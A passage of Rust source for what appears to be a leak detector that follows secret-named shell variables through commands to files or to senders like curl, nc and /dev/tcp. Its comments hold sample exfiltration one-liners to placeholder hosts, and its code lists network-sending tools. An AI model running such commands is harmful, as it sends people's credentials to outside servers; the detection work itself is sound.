//! Follows the value of a variable with a secret's name through the commands,
//! to a file they write or to a program that sends it to a server.

use std::collections::{HashMap, HashSet};
use std::ops::Range;
use std::rc::Rc;

use cmdfacts::glob::meets;
use cmdfacts::quote::dequote;
use cmdfacts::roles::{self, Arg};
use cmdfacts::text::{basename, holds, is_name_byte, is_one_of, name_len};
use cmdfacts::{
    Command, Fact, Kind, Node, Part, Piece, Redirect, Role, Script, Shape, Word, assigns, literal,
    output, words_of,
};

use super::{Leak, Sort};
use crate::lists::Lists;
use crate::reading::Reading;
use crate::rules::code_text::{Codes, Language};
use crate::rules::env_reads::{Flow, hides_all};
use crate::rules::shell_text::{Scripts, is_shell, joined, runs_words, without_option};
use crate::world::World;

/// Stands for the value in a text that another shell gets.
const VALUE: u8 = 1;

/// The most that is kept of what a variable stands for.
const MOST: usize = 1 << 20;

/// The most that is read of the texts that the shell puts together.
const MOST_READ: usize = 2 << 20;

/// How often a text that the shell puts together may hold another one.
const DEEPEST: usize = 8;

pub fn check(reading: &Reading<'_>) -> Option<Leak> {
    let found = of(reading).into_iter().find(|spread| spread.found);
    found.map(|spread| spread.sink)
}

/// What a command does with the values of its secret variables, once for each
/// place they may not go to. Nothing if it uses no such variable.
pub fn of<'a>(reading: &Reading<'a>) -> Vec<Spread<'a>> {
    let mut names = variables(reading.text).map(|(name, _)| name);
    let uses_one = reading.text.contains(&VALUE)
        || names.any(|name| is_secret(name, Leak::ToServer))
        || holds(reading.text, b".env")
        || hides_all(reading.text)
        || has_secret_word(reading.text) && client_in(&dequote(reading.text)).is_some();
    if !uses_one {
        return Vec::new();
    }
    let sends = may_send(&dequote(reading.text)).then_some((Leak::ToServer, true));
    let sinks = [(Leak::ToFile, false), (Leak::ToServer, false)];
    let spreads = sinks.into_iter().chain(sends).map(|(sink, to_sender)| {
        let mut spread = Spread::new(reading, sink);
        spread.to_sender = to_sender;
        // A loop or a function can use a variable before the command that sets it.
        for _ in 0..2 {
            spread.script(&reading.script, reading.text, false);
        }
        spread
    });
    spreads.collect()
}

// The variables that a text names, each with the place behind its name.
fn variables(text: &[u8]) -> impl Iterator<Item = (&[u8], usize)> {
    memchr::memchr_iter(b'$', text).filter_map(|at| {
        let from = at + 1 + usize::from(text.get(at + 1) == Some(&b'{'));
        let len = name_len(text.get(from..)?);
        (len > 0).then(|| (&text[from..from + len], from + len))
    })
}

/// Which outputs carry the value.
#[derive(Clone, Copy, Default)]
struct Printed {
    out: bool,
    err: bool,
    // The other descriptors, one bit for each.
    more: u32,
    // Whether a pipe right behind the command gets it, whatever its
    // redirections say.
    to_pipe: bool,
    // Whether what prints it is known to print what it gets. `docker login`
    // may only take it.
    is_sure: bool,
}

impl Printed {
    fn add(&mut self, other: Printed) {
        self.is_sure |= other.is_sure;
        self.out |= other.out;
        self.err |= other.err;
        self.more |= other.more;
    }
}

#[derive(Clone, Copy, PartialEq)]
enum Goes {
    Out,
    Err,
    /// To a descriptor that what stands around the command opens.
    More(usize),
    File,
    Server,
}

pub struct Spread<'a> {
    world: &'a World<'a>,
    lists: &'a Lists,
    pub sink: Leak,
    // Whether the server is that of `nc`, `mail` and the like. What a program
    // prints that only got the value as a word does not count there:
    // `mysqldump -p"$PASSWORD" app | nc h 80`.
    to_sender: bool,
    // Whether it is only a guess that a shell reads the text.
    is_guess: bool,
    // The variables that got the value.
    names: HashSet<Vec<u8>>,
    // What the variables that the command sets stand for.
    texts: HashMap<Vec<u8>, Vec<Vec<u8>>>,
    // Whether `$1` and the like carry the value.
    in_arguments: bool,
    depth: usize,
    // How much was read of the texts that the shell puts together.
    read: usize,
    // Whether the here-documents of the script that is read now carry it.
    bodies: HashMap<usize, bool>,
    // Whether the command that is read next has a pipe of its own as its input.
    is_piped: bool,
    // Whether the input comes from a program that may only take the value.
    is_unsure: bool,
    // Whether the `>(...)` that is read next gets it.
    into_code: bool,
    // Which texts of the command that is read now are code of another language.
    codes: Rc<Codes>,
    // Whether a function of the text prints it, and whether the text runs curl
    // or wget anywhere.
    from_functions: Printed,
    functions: HashSet<Vec<u8>>,
    has_client: bool,
    // Whether the words that are read now may go to curl or wget, and whether
    // any name may stand for them.
    to_client: bool,
    has_alias: bool,
    // The line of the text that was asked for last, and where it first names
    // one of the two.
    line: Option<(Range<usize>, Option<usize>)>,
    found: bool,
}

impl<'a> Spread<'a> {
    fn new(reading: &Reading<'a>, sink: Leak) -> Self {
        Spread {
            world: reading.world,
            lists: reading.lists,
            sink,
            to_sender: false,
            is_guess: false,
            names: HashSet::new(),
            texts: HashMap::new(),
            in_arguments: false,
            depth: 0,
            read: 0,
            bodies: HashMap::new(),
            is_piped: false,
            is_unsure: false,
            into_code: false,
            codes: reading.codes(),
            from_functions: Printed::default(),
            functions: HashSet::new(),
            has_client: false,
            to_client: false,
            has_alias: false,
            line: None,
            found: false,
        }
    }

    /// Whether these words let the value go once another shell reads them. The
    /// shell of the command has put the value into them.
    pub fn is_in(&mut self, words: &[&Word], text: &[u8], sort: Sort) -> bool {
        let said: Vec<_> = words.iter().map(|word| self.said(word, text)).collect();
        let said = said.join(&b' ');
        let said = &said[super::start_of_value(&said)..];
        // `echo 'curl -d $1 x' | bash -s "$TOKEN"`
        let in_arguments = self.in_arguments && said.contains(&b'$');
        if !(said.contains(&VALUE) || in_arguments) || !said.iter().any(u8::is_ascii_whitespace) {
            return false;
        }
        self.read += said.len();
        if self.read > MOST_READ {
            return true;
        }
        let reading = Reading::new(said, self.world, self.lists);
        let mut inner = Spread::new(&reading, self.sink);
        inner.to_sender = self.to_sender;
        inner.is_guess = sort == Sort::Guess;
        inner.in_arguments = in_arguments;
        inner.read = self.read;
        for _ in 0..2 {
            inner.script(&reading.script, said, false);
        }
        self.read = inner.read;
        inner.found
    }

    fn script(&mut self, script: &Script, around: &[u8], input: bool) -> Printed {
        let text = script.text.as_deref().unwrap_or(around);
        let outer = std::mem::take(&mut self.bodies);
        if script.text.is_none() {
            self.bodies.clone_from(&outer);
        }
        let line = self.line.take();
        self.read_bodies(&script.nodes, text);
        let printed = self.nodes(&script.nodes, text, input);
        self.line = line;
        self.bodies = outer;
        printed
    }

    fn read_bodies(&mut self, nodes: &[Node], text: &[u8]) {
        for node in nodes {
            match &node.kind {
                Kind::Body(body) => {
                    let carries = self.word(&body.text, text);
                    let shows = self.shows(&body.text, text, false);
                    self.bodies.insert(body.id, shows || carries);
                    self.found |= carries
                        && self.sink == Leak::ToServer
                        && self.is_run(&body.text)
                        && names_a_server(&text[body.text.span.clone()]);
                }
                Kind::Compound(_, inner) => self.read_bodies(inner, text),
                _ => {}
            }
        }
    }

    fn nodes(&mut self, nodes: &[Node], text: &[u8], input: bool) -> Printed {
        let mut all = Printed::default();
        let mut last = Printed::default();
        let (mut stdin, mut piped) = (input, false);
        // Whether the statements before this one print it for sure.
        let mut is_printed = false;
        let around = self.is_unsure;
        for node in nodes {
            let raw = &text[node.span.clone()];
            self.is_piped = piped;
            let printed = match &node.kind {
                Kind::Command(command) => self.command(command, text, stdin),
                Kind::Compound(shape, inner) => self.compound(*shape, inner, text, stdin),
                Kind::Body(body) => match &body.script {
                    Some(script) => self.script(script, text, false),
                    None => continue,
                },
                Kind::Operator => {
                    match raw {
                        b"|" | b"|&" => {
                            stdin = last.out || last.to_pipe || raw == b"|&" && last.err;
                            self.is_unsure = last.out && !last.is_sure;
                            all.out = is_printed;
                            all.is_sure &= all.out || all.err || all.more != 0;
                            piped = true;
                        }
                        b"\n" if piped => {}
                        _ => {
                            (stdin, piped) = (input, false);
                            self.is_unsure = around;
                            is_printed |= last.out && last.is_sure;
                        }
                    }
                    continue;
                }
                Kind::Unread(_) => {
                    self.found |= self.unread(raw);
                    continue;
                }
                _ => continue,
            };
            piped = false;
            last = printed;
            all.add(printed);
        }
        self.is_unsure = around;
        all
    }

    fn unread(&self, raw: &[u8]) -> bool {
        // `a > b` is code of another language too.
        if self.is_guess && self.sink == Leak::ToFile {
            return false;
        }
        // `curl -d "$(python3 -c 'print(API_KEY)')" x`
        if self.sink == Leak::ToServer && has_client_line(raw, false) {
            return true;
        }
        (raw.contains(&VALUE) || variables(raw).any(|(name, _)| self.is_secret(name)))
            && match self.sink {
                Leak::ToFile => raw.contains(&b'>') || holds(raw, b"tee"),
                _ => holds(raw, b"curl") || holds(raw, b"wget"),
            }
    }

    fn compound(&mut self, shape: Shape, nodes: &[Node], text: &[u8], input: bool) -> Printed {
        let stdin = self.stdin(nodes, text, input);
        if shape == Shape::Loop {
            let mut words = nodes.iter().filter_map(|n| match &n.kind {
                Kind::Word(word) => Some(word),
                _ => None,
            });
            if let Some(name) = words.next() {
                if words.any(|word| self.word(word, text)) {
                    self.names.insert(text[name.span.clone()].to_vec());
                }
            }
        }
        let printed = self.nodes(nodes, text, stdin);
        if shape == Shape::Function {
            let name = nodes.iter().find_map(|n| match &n.kind {
                Kind::Word(word) => literal(word),
                _ => None,
            });
            self.functions.extend(name.map(<[u8]>::to_vec));
            self.from_functions.add(Printed {
                out: printed.out || printed.err,
                is_sure: printed.is_sure,
                ..Printed::default()
            });
            return Printed::default();
        }
        self.sent(printed, nodes, text)
    }

    fn command(&mut self, command: &Command, text: &[u8], input: bool) -> Printed {
        // A name that only the running shell knows, a function or an alias may
        // stand for one that its line names.
        let is_named = command.trusted && matches!(command.name, Fact::Known(_));
        self.has_alias |= command.name == Fact::Known(b"alias".to_vec());
        let mut to_client = !is_named || self.has_alias;
        for word in words_of(command) {
            // `bash -c "curl -d $(CODE) x"`
            to_client |= word.role == Role::Program("sh") && word.script.is_none();
            if matches!(word.role, Role::Name | Role::Unknown) && is_client(word) {
                to_client = true;
                // Its line may not hold the name as it is: `cu"rl"`.
                let at = word.span.start;
                if self.client_before(at, text).is_none() {
                    self.line.as_mut().map(|(_, client)| client.insert(at));
                }
            }
        }
        let around = std::mem::replace(&mut self.to_client, to_client);
        let printed = self.run(command, text, input);
        self.to_client = around;
        printed
    }

    // Whether a curl or wget stands before this place on its line, and the end
    // of that line.
    fn client_before(&mut self, at: usize, text: &[u8]) -> Option<usize> {
        let is_here = |line: &Range<usize>| line.start <= at && at <= line.end;
        let known = self.line.take().filter(|(line, _)| is_here(line));
        let (line, client) = known.unwrap_or_else(|| {
            let start = memchr::memrchr(b'\n', &text[..at]).map_or(0, |at| at + 1);
            let end = memchr::memchr(b'\n', &text[at..]).map_or(text.len(), |len| at + len);
            let client = client_in(&text[start..end]).map(|len| start + len);
            (start..end, client)
        });
        let end = line.end;
        self.line = Some((line, client));
        client.filter(|client| *client < at).map(|_| end)
    }

    fn run(&mut self, command: &Command, text: &[u8], input: bool) -> Printed {
        let stdin = self.stdin(&command.nodes, text, input);
        let args: Vec<&Word> = output::after_name(command).collect();
        let before = words_of(command).count() - args.len();
        for word in words_of(command).take(before) {
            self.assign(word, text);
        }
        let name: &[u8] = match &command.name {
            Fact::Known(name) => name,
            _ => b"$",
        };
        let mut printed = Printed::default();
        let mut has_script = false;
        let (mut given, mut shown) = (false, false);
        // The last word that carries it.
        let mut last_given = None;
        // The words behind a curl that another program starts, or that only the
        // running shell knows: `"${CURL:-curl}"`.
        let first = words_of(command).find(|w| !assigns(w, text));
        let first_unknown = first.filter(|_| name == b"$" || self.has_alias);
        let is_curl = |w: &Word| {
            may_be(b"curl", w, text)
                || may_be(b"wget", w, text)
                || self.client_before(w.span.start, text).is_some()
        };
        let mut client = first_unknown.is_some_and(is_curl).then_some(false);
        let mut said = Vec::new();
        let mut scripts = Scripts::default();
        for word in words_of(command).take(before) {
            scripts.is_next(word, text);
        }
        // `run("curl https://a/" + process.env[process.argv[1]])' API_KEY`
        let named = |w: &&Word| has_secret_word(&text[w.span.clone()]);
        let last_named = args.iter().rfind(|w| named(w)).map_or(0, |w| w.span.start);
        for (at, word) in args.iter().enumerate() {
            let is_script = scripts.is_next(word, text);
            if let Some(script) = &word.script {
                has_script = true;
                printed.add(self.script(script, text, stdin));
                continue;
            }
            // `tee >(curl -d @- x)`
            self.into_code = stdin && text[word.span.clone()].starts_with(b">(");
            let carries = self.word(word, text);
            let is_named = last_named > word.span.start;
            let is_shown = self.shows(word, text, is_named);
            shown |= is_shown;
            given |= is_shown || carries;
            last_given = carries.then_some(at).or(last_given);
            if matches!(word.role, Role::Unknown | Role::Option) {
                // `docker exec -e T=$T x`
                self.assign(word, text);
                if is_script {
                    has_script = true;
                    let script = self.said(word, text);
                    printed.add(self.text(without_option(&script), stdin));
                }
                if has_script {
                    continue;
                }
            }
            client = client.map(|given| given || carries);
            if word.role == Role::Unknown && is_client(word) {
                client.get_or_insert(false);
            }
            if matches!(word.role, Role::Program("sh") | Role::Unknown) && literal(word).is_none() {
                said.push(self.said(word, text));
            } else if word.role == Role::Program("sh") || runs_words(name) {
                said.push(literal(word).unwrap_or_default().to_vec());
            }
        }
        let is_read = args.iter().any(|w| w.script.is_some());
        // `eval` and `ssh` join their words.
        let words = if is_read { Vec::new() } else { joined(command) };
        if !words.is_empty() {
            let words: Vec<_> = words.into_iter().map(|w| self.said(w, text)).collect();
            said = vec![words.join(&b' ')];
        }
        // `c="curl -d $T x"; $c`
        let first = first.filter(|_| name == b"$");
        if first.is_some_and(|word| self.names_a_text(word, text)) {
            let words = words_of(command).filter(|w| !assigns(w, text));
            let words: Vec<_> = words.map(|w| self.said(w, text)).collect();
            said.push(words.join(&b' '));
        }
        for said in said {
            if said.contains(&VALUE) && said.contains(&b' ') {
                printed.add(self.text(&said, stdin));
            }
        }
        // A shell and `set` make `$1` of their words.
        self.in_arguments |= given && (has_script || is_shell(name) || name == b"set");
        // `bash -s -- "$T" <<< 'curl -d "$1" x'`
        for redirect in redirects(&command.nodes) {
            if let Some(script) = &redirect.target.script {
                printed.add(self.script(script, text, false));
            }
        }
        // Code of another language that holds an address and gets the value, or
        // a `curl` that `"$@"` starts later.
        let targets = redirects(&command.nodes).map(|r| &r.target);
        let words: Vec<&Word> = words_of(command).chain(targets).collect();
        let code = words.iter().filter(|w| self.is_run(w));
        let code: Vec<&[u8]> = code.map(|w| &text[w.span.clone()]).collect();
        // `sys.argv`, `ARGV` and `Deno.args`
        let takes_args = code
            .iter()
            .any(|code| holds(&code.to_ascii_lowercase(), b"arg"));
        let mut gets =
            |w: &Word| (self.is_run(w) || takes_args && !assigns(w, text)) && self.word(w, text);
        let is_code = code.iter().any(|code| names_a_server(code)) && words.iter().any(|w| gets(w));
        let is_kept = name == b"set" && client == Some(true);
        self.found |= self.sink == Leak::ToServer && (is_code || is_kept);
        // What it reads becomes words of the command.
        given |= stdin && command.has_wrapper("xargs");
        let is_device = |w: &Word| literal(w).is_some_and(|w| w.starts_with(b"/dev/"));
        match name {
            _ if has_script => {}
            b"curl" | b"wget" => {
                self.has_client = true;
                let mut targets = redirects(&command.nodes);
                let given = given || targets.any(|r| self.word(&r.target, text));
                self.found |= self.sink == Leak::ToServer && (given || stdin);
                printed.out = given || stdin;
            }
            // Also a command of assignments alone.
            b"" | b"export" | b"declare" | b"typeset" | b"local" | b"readonly" => {
                for word in &args {
                    self.assign(word, text);
                }
            }
            b"read" | b"mapfile" | b"readarray" => {
                if stdin {
                    let names = args.iter().filter_map(|w| literal(w));
                    self.names.extend(names.map(<[u8]>::to_vec));
                    self.names.insert(b"REPLY".to_vec());
                }
            }
            b"echo" | b"printf" => (printed.out, printed.is_sure) = (given, given),
            _ if is_one_of(name, "test [ [[ true false : unset set cd exit return") => {}
            _ => {
                let prints_text = output::prints_text(command);
                let words = || {
                    let own = words_of(command).nth(before.wrapping_sub(1));
                    let own = own.and_then(literal).unwrap_or(name).to_vec();
                    let args = args.iter().map(|w| match literal(w) {
                        Some(word) => word.to_vec(),
                        // `--env=A="$B"`
                        None => dequote(&text[w.span.clone()]),
                    });
                    std::iter::once(own).chain(args).collect::<Vec<_>>()
                };
                let is_echo = given && is_echo(&words());
                let prints_it = (given || stdin && !self.is_unsure) && prints_text;
                printed.is_sure |= shown || is_echo || prints_it;
                // Code, a function of the text and `docker exec x echo` may
                // print their words.
                let is_of_text = self.functions.contains(name) || self.has_alias;
                let prints_words = prints_text || is_echo || is_of_text;
                let may_print = || prints_words || !code.is_empty() || echoes(&words());
                printed.out |= stdin || shown || given && (!self.to_sender || may_print());
                if let Some(given) = client {
                    self.has_client = true;
                    self.found |= self.sink == Leak::ToServer && (given || stdin);
                }
                if self.to_sender && (stdin || given) {
                    let words = words();
                    let sends_it = |at: usize| {
                        let sends_words = basename(&words[at]) == b"mail";
                        stdin || sends_words && last_given.is_some_and(|last| last >= at)
                    };
                    self.found |= sender(&words).is_some_and(sends_it);
                }
                // Where the table does not tell what the words are: a name that
                // may be tee, or a tee behind a program that may run it.
                let is_known = command.trusted && name != b"$";
                let tee = match words_of(command).nth(before.saturating_sub(1)) {
                    Some(first) if !is_known && may_be(b"tee", first, text) => Some(0),
                    _ => {
                        let is_tee = |w: &&Word| {
                            let is_named = literal(w).is_some_and(|w| basename(w) == b"tee");
                            is_named && w.role == Role::Unknown
                        };
                        args.iter().position(is_tee).map(|at| at + 1)
                    }
                };
                let is_file =
                    |w: &&Word| !is_device(w) && !literal(w).is_some_and(|w| w.starts_with(b"-"));
                let writes = args.iter().any(|w| w.role == Role::Write && !is_device(w))
                    || tee.is_some_and(|at| args[at..].iter().any(is_file));
                self.found |= self.sink == Leak::ToFile && stdin && writes;
                // A function or an alias of the text.
                if !command.trusted {
                    printed.add(self.from_functions);
                    self.found |= self.sink == Leak::ToServer && self.has_client && printed.out;
                }
            }
        }
        self.sent(printed, &command.nodes, text)
    }

    // What the commands of a text that this one puts together print.
    fn text(&mut self, said: &[u8], input: bool) -> Printed {
        if self.depth == DEEPEST {
            return Printed::default();
        }
        self.read += said.len();
        if self.read > MOST_READ {
            // Nobody can say where so much text takes the value.
            self.found = true;
            return Printed::default();
        }
        self.depth += 1;
        let inner = Reading::new(said, self.world, self.lists);
        let around = std::mem::replace(&mut self.codes, inner.codes());
        let printed = self.script(&inner.script, said, input);
        self.codes = around;
        self.depth -= 1;
        printed
    }

    // Whether an interpreter runs the text of a word.
    fn is_run(&self, word: &Word) -> bool {
        self.codes.get(word).is_some_and(|code| code.is_run)
    }

    // Whether an interpreter runs the text of a word that shows a secret
    // variable. It may also send or write it by itself. `is_named` tells whether
    // a later word of the command has a secret's name.
    fn shows(&mut self, word: &Word, text: &[u8], is_named: bool) -> bool {
        let Some(code) = self.codes.get(word) else {
            return false;
        };
        if !code.is_run && !self.codes.runs_files {
            return false;
        }
        let said = super::outline(word, text);
        if self.sink == Leak::ToServer {
            // `run("curl https://a/" + process.env.API_KEY)`
            self.found |= has_client_line(&said, is_named);
        }
        if !code.is_run || code.language != Language::Js {
            return false;
        }
        let flow = Flow::of(&said);
        let prints_last = prints_last(word, text);
        self.found |= match self.sink {
            Leak::ToFile => flow.written,
            _ => flow.sent,
        };
        let prints = || prints_last || holds(&said, b"console.") || holds(&said, b"stdout");
        flow.shown
            || flow.last && prints_last
            || self.sink == Leak::ToServer && flow.returned && prints()
    }

    // Whether the shell puts the text of a variable here that the command set.
    fn names_a_text(&self, word: &Word, text: &[u8]) -> bool {
        let mut names = variables(&text[word.span.clone()]);
        names.any(|(name, _)| self.texts.contains_key(name))
    }

    // The text another shell gets for a word that this one fills in.
    fn said(&mut self, word: &Word, text: &[u8]) -> Vec<u8> {
        let mut said = Vec::new();
        for piece in &word.pieces {
            let raw = &text[piece.span.clone()];
            let known = match &piece.part {
                Part::Param(..) => variables(raw)
                    .next()
                    .and_then(|(name, _)| self.texts.get(name)),
                _ => None,
            };
            if let Some(known) = known {
                // Each value may be a command, or belong to the one before it.
                let gap: &[u8] = if said.is_empty() { b"\n" } else { b" " };
                said.extend(known.join(gap));
                continue;
            }
            match &piece.part {
                Part::Mark => {}
                Part::Array(nodes) => {
                    for node in nodes {
                        let Kind::Word(word) = &node.kind else {
                            continue;
                        };
                        let item = self.said(word, text);
                        let is_one = !item.iter().any(u8::is_ascii_whitespace);
                        let quote: &[u8] = if is_one { b"" } else { b"\"" };
                        said.extend([quote, &item, quote, b" "].concat());
                    }
                }
                Part::Param(..) | Part::Code(_) | Part::Arithmetic(_) | Part::Unsure => {
                    if self.pieces(std::slice::from_ref(piece), text) {
                        said.push(VALUE);
                    } else {
                        said.extend(b"${_}");
                    }
                }
                _ => said.extend(&text[piece.span.clone()]),
            }
        }
        said
    }

    fn assign(&mut self, word: &Word, text: &[u8]) {
        let raw = &text[word.span.clone()];
        // `docker exec --env=T=$T x`
        let bare = |raw: &'_ [u8]| usize::from(raw.starts_with(b"\""));
        let raw = &raw[bare(raw)..];
        let raw = match raw.strip_prefix(b"--env=").or(raw.strip_prefix(b"-e")) {
            Some(rest) => &rest[bare(rest)..],
            None => raw,
        };
        let name = raw[..name_len(raw)].to_vec();
        let rest = &raw[name.len()..];
        let is_part = rest.starts_with(b"[") && holds(rest, b"]=");
        if name.is_empty() || !(rest.starts_with(b"=") || rest.starts_with(b"+=") || is_part) {
            return;
        }
        let carries = self.word(word, text);
        if carries {
            self.names.insert(name.clone());
        }
        let said = self.said(word, text);
        let said = said.strip_prefix(b"--env=").unwrap_or(&said);
        let end = said.iter().position(|b| *b == b'=').map_or(0, |at| at + 1);
        let (said, adds) = (&said[end..], said[..end].ends_with(b"+="));
        let known = self.texts.entry(name).or_default();
        let len: usize = known.iter().map(Vec::len).sum();
        let is_known = known.iter().any(|known| known == said);
        match known.last_mut() {
            // Nobody writes so long a command by hand.
            _ if len + said.len() > MOST => self.found |= carries,
            Some(last) if adds => last.extend([b" ", said].concat()),
            _ if is_known => {}
            _ => known.push(said.to_vec()),
        }
    }

    // Whether the standard input that the redirections leave carries the value.
    // zsh gives a command all of them, one after the other, and its pipe too.
    fn stdin(&mut self, nodes: &[Node], text: &[u8], input: bool) -> bool {
        let mut carries = std::mem::take(&mut self.is_piped) && input;
        let mut is_replaced = false;
        for redirect in redirects(nodes) {
            carries |= match &text[redirect.op.clone()] {
                b"<<" | b"<<-" => redirect
                    .body
                    .and_then(|id| self.bodies.get(&id).copied())
                    .unwrap_or(false),
                b"<" | b"<<<" => self.word(&redirect.target, text),
                _ => continue,
            };
            is_replaced = true;
        }
        if is_replaced { carries } else { input }
    }

    // Where the redirections send what a command prints. zsh serves all of them.
    fn sent(&mut self, printed: Printed, nodes: &[Node], text: &[u8]) -> Printed {
        let mut to = HashMap::from([(1, vec![Goes::Out]), (2, vec![Goes::Err])]);
        let mut redirected = HashSet::new();
        let mut send = |to: &mut HashMap<usize, Vec<Goes>>, from: usize, goes: &[Goes]| {
            let all = to.entry(from).or_default();
            if redirected.insert(from) {
                all.clear();
            }
            // Each place once: `>&1 >&1` would double them each time.
            for one in goes {
                if !all.contains(one) {
                    all.push(*one);
                }
            }
        };
        for redirect in redirects(nodes) {
            let op = &text[redirect.op.clone()];
            if !op.contains(&b'>') {
                continue;
            }
            let number = |digits: &[u8]| std::str::from_utf8(digits).ok()?.parse::<usize>().ok();
            let from = number(&text[redirect.fd.clone()]);
            let target = literal(&redirect.target);
            let copied = target.and_then(number).filter(|_| op == b">&");
            let mut goes = match target {
                _ if copied.is_some() => behind(&to, copied.unwrap_or_default()),
                Some(b"-") if op == b">&" => Vec::new(),
                Some(b"/dev/stdout") => to[&1].clone(),
                Some(b"/dev/stderr") => to[&2].clone(),
                Some(path) if path.starts_with(b"/dev/") => Vec::new(),
                _ => vec![Goes::File],
            };
            // bash opens a connection for these: `> "/dev/tcp/$H/80"`.
            let name = dequote(&text[redirect.target.span.clone()]);
            if name.starts_with(b"/dev/tcp/") || name.starts_with(b"/dev/udp/") {
                goes.push(Goes::Server);
            }
            send(&mut to, from.unwrap_or(1), &goes);
            if op.starts_with(b"&") || op == b">&" && copied.is_none() && from.is_none() {
                send(&mut to, 2, &goes);
            }
        }
        // In bash, `2>&1 > /dev/null |` is how a command pipes only its errors. In
        // zsh its output goes to the pipe too.
        let only_errors = self.sink == Leak::ToFile && to[&2].contains(&Goes::Out);
        let mut left = Printed {
            to_pipe: printed.out && !only_errors,
            ..Printed::default()
        };
        let more = (0..u32::BITS as usize).filter(|fd| (printed.more >> fd) & 1 == 1);
        let carried = [(printed.out, 1), (printed.err, 2)].into_iter();
        let carried = carried.filter_map(|(carries, fd)| carries.then_some(fd));
        for goes in carried.chain(more).flat_map(|fd| behind(&to, fd)) {
            match goes {
                Goes::Out => left.out = true,
                Goes::Err => left.err = true,
                Goes::More(fd) => left.more |= 1u32.checked_shl(fd as u32).unwrap_or_default(),
                Goes::File => self.found |= self.sink == Leak::ToFile,
                Goes::Server => self.found |= self.to_sender,
            }
        }
        left.is_sure = printed.is_sure && (left.out || left.err || left.more != 0);
        left
    }

    // Whether a word holds the value once the shell has read it.
    fn word(&mut self, word: &Word, text: &[u8]) -> bool {
        self.pieces(&word.pieces, text)
    }

    fn pieces(&mut self, pieces: &[Piece], text: &[u8]) -> bool {
        let mut carries = false;
        for piece in pieces {
            carries |= match &piece.part {
                Part::Param(Some(name), _) => {
                    self.is_secret(name)
                        || self.in_arguments
                            && matches!(name.first(), Some(b'0'..=b'9' | b'@' | b'*'))
                }
                Part::Param(None, inner) => {
                    let raw = text[piece.span.clone()].strip_prefix(b"${");
                    let raw = raw.unwrap_or_default();
                    let (name, rest) = raw.split_at(name_len(raw));
                    let rest = rest.strip_prefix(b":").unwrap_or(rest);
                    let is_argument = || {
                        let raw = &text[piece.span.clone()];
                        let raw = raw.strip_prefix(b"${").unwrap_or(&raw[1..]);
                        raw.first()
                            .is_some_and(|b| b.is_ascii_digit() || b"@*".contains(b))
                    };
                    self.pieces(inner, text)
                        || !rest.starts_with(b"+") && self.is_secret(name)
                        || self.in_arguments && is_argument()
                }
                Part::Code(script) => {
                    // `curl -d "$(python3 -c CODE)" x`, with the name of a secret
                    // on the line of the curl.
                    let end = match self.to_client && self.sink == Leak::ToServer {
                        true => self.client_before(piece.span.start, text),
                        false => None,
                    };
                    let is_named = end.is_some_and(|end| {
                        has_secret_word(&text[piece.span.start..end.min(piece.span.end)])
                    });
                    // Its own words were read with it.
                    let around = std::mem::replace(&mut self.to_client, false);
                    let input = std::mem::take(&mut self.into_code);
                    let printed = self.script(script, text, input);
                    self.to_client = around;
                    printed.out || is_named
                }
                Part::Array(nodes) => {
                    let words = nodes.iter().filter_map(|n| match &n.kind {
                        Kind::Word(word) => Some(word),
                        _ => None,
                    });
                    words.fold(false, |any, word| self.word(word, text) || any)
                }
                Part::Text => text[piece.span.clone()].contains(&VALUE),
                _ => false,
            };
        }
        carries
    }

    fn is_secret(&self, name: &[u8]) -> bool {
        self.names.contains(name) || is_secret(name, self.sink)
    }
}

fn is_secret(name: &[u8], sink: Leak) -> bool {
    names_secret(name) || sink != Leak::ToFile && has_secret_word(name)
}

// Whether an option before some code prints what the code ends with: `node -p`.
fn prints_last(word: &Word, text: &[u8]) -> bool {
    let raw = &text[word.span.clone()];
    let glued = raw.iter().position(|b| b"'\"".contains(b));
    let before = match glued {
        Some(at) if at > 0 => &raw[..at],
        _ => text[..word.span.start].trim_ascii_end(),
    };
    let mut words = before.rsplit(u8::is_ascii_whitespace);
    let option = words.next().unwrap_or_default();
    is_one_of(option, "-p -pe -ep --print --print=") || words.next() == Some(b"-p")
}

// Where a descriptor leads, by the redirections read so far.
fn behind(to: &HashMap<usize, Vec<Goes>>, fd: usize) -> Vec<Goes> {
    to.get(&fd).cloned().unwrap_or_else(|| vec![Goes::More(fd)])
}

// Whether a text may name a program of `sender`, or a connection of bash.
fn may_send(text: &[u8]) -> bool {
    let names = [
        "nc",
        "netcat",
        "socat",
        "telnet",
        "mail",
        "s_client",
        "/dev/tcp/",
        "/dev/udp/",
    ];
    names.iter().any(|name| holds(text, name.as_bytes()))
}

// Where these words start a program that sends to a server what it reads. Of
// these only `mail` sends its words too, and curl and wget have rules of their own.
fn sender(words: &[Vec<u8>]) -> Option<usize> {
    started(words, |at| {
        let name = basename(&words[at]);
        // `./mail` and `myorg/mail` are something else.
        let dir = &words[at][..words[at].len() - name.len()];
        let is_program = dir.is_empty() || dir.starts_with(b"/") && dir.ends_with(b"bin/");
        is_program
            && (is_one_of(name, "nc ncat netcat socat telnet mail")
                || name == b"openssl" && words.get(at + 1).is_some_and(|w| w == b"s_client"))
    })
}

// Whether these words print what stands behind them. `print` is a builtin of zsh.
fn is_echo(words: &[Vec<u8>]) -> bool {
    let first = behind_wrappers(words).first();
    first.is_some_and(|w| is_one_of(basename(w), "echo printf") || w == b"print")
}

// Whether another program starts one that prints its words.
fn echoes(words: &[Vec<u8>]) -> bool {
    let words = behind_wrappers(words);
    started(words, |at| is_one_of(basename(&words[at]), "echo printf")).is_some()
}

// The words without `sudo -u a`, `timeout 5` and the like before them. The tree
// keeps those where a function or an alias may have their name.
fn behind_wrappers(mut words: &[Vec<u8>]) -> &[Vec<u8>] {
    const MOST: usize = 32;
    for _ in 0..MOST {
        let Some((name, args)) = words.split_first() else {
            break;
        };
        let args: Vec<_> = args.iter().map(|word| Arg::Known(word)).collect();
        let given = roles::assign(basename(name), &args);
        if !matches!(given.last(), Some((Role::Command, _))) {
            break;
        }
        let behind = &words[given.len()..];
        // `env A=b echo x`
        let is_set = |w: &&Vec<u8>| name_len(w) > 0 && w.get(name_len(w)) == Some(&b'=');
        words = &behind[behind.iter().take_while(is_set).count()..];
    }
    words
}

// The first of these words that is such a program and that the words before it
// start.
fn started(words: &[Vec<u8>], is_program: impl Fn(usize) -> bool) -> Option<usize> {
    // Each place is looked at with all the words before it.
    const MOST_PLACES: usize = 32;
    // A package or a script of the project: `npx mail`. And an account: `su mail`.
    const OTHERS: &str = "npx bunx pnpx npm pnpm yarn bun su runuser";
    let places = (0..words.len()).filter(|at| is_program(*at));
    let is_run = |at: &usize| match &words[..*at] {
